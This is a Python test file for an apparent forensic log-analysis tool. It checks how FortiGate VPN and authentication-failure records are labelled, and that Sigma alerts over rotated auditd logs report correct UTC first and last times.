def test_fortigate_vpn_sessions_are_labelled_but_not_findings():
    """AE-125: `reason` labels every record worth reading first, `suspicious` all
    of them but the SSL-VPN sessions -- one per session, context, which would bury
    report.txt's Findings -- since `suspicious` is what the Findings read."""
    from artifact_engine.handlers.lin_fortigate import _judge

    vpn = {"type": "event", "subtype": "endpoint", "connection_type": "sslvpn"}
    bad = {"type": "event", "subtype": "user", "action": "authentication", "status": "failure"}
    assert _judge(vpn) == ("", "sslvpn_session")
    assert _judge(bad) == ("yes", "auth_failed")
    assert _judge({"type": "traffic"}) == ("", "")


def test_sigma_auditd_times_are_utc_and_span_the_rotations(tmp_path, monkeypatch):
    """AE-125: an auditd record's time is its epoch, written as UTC; the rotations
    are read newest first, so first and last are the earliest and latest, not the
    last one read."""
    import csv

    from artifact_engine.core.sigma_engine import CompiledRule
    from artifact_engine.handlers import lin_sigma

    rules = (CompiledRule("User command", "medium", "id9", "", "auditd", "auditd",
                          "SELECT * FROM auditd WHERE type = 'USER_CMD'"),)
    monkeypatch.setattr(lin_sigma, "load_rules", lambda custom=None, fork=None: rules)
    audit = tmp_path / "[root]" / "var" / "log" / "audit"
    audit.mkdir(parents=True)
    line = "type=USER_CMD msg=audit({}:{}): pid=7 uid=0 cmd=6964 res=success\n"
    (audit / "audit.log.1").write_text(line.format("1700000000.000", 10), encoding="utf-8")
    (audit / "audit.log").write_text(line.format("1700003600.000", 10), encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_sigma.run(_ctx(tmp_path, out))
    with open(out / "alert_log_sigma.csv", encoding="utf-8", newline="") as fh:
        rows = list(csv.DictReader(fh))
    assert [(r["first_seen_utc"], r["last_seen_utc"], r["count"]) for r in rows] == [
        ("2023-11-14 22:13:20", "2023-11-14 23:13:20", "2")]
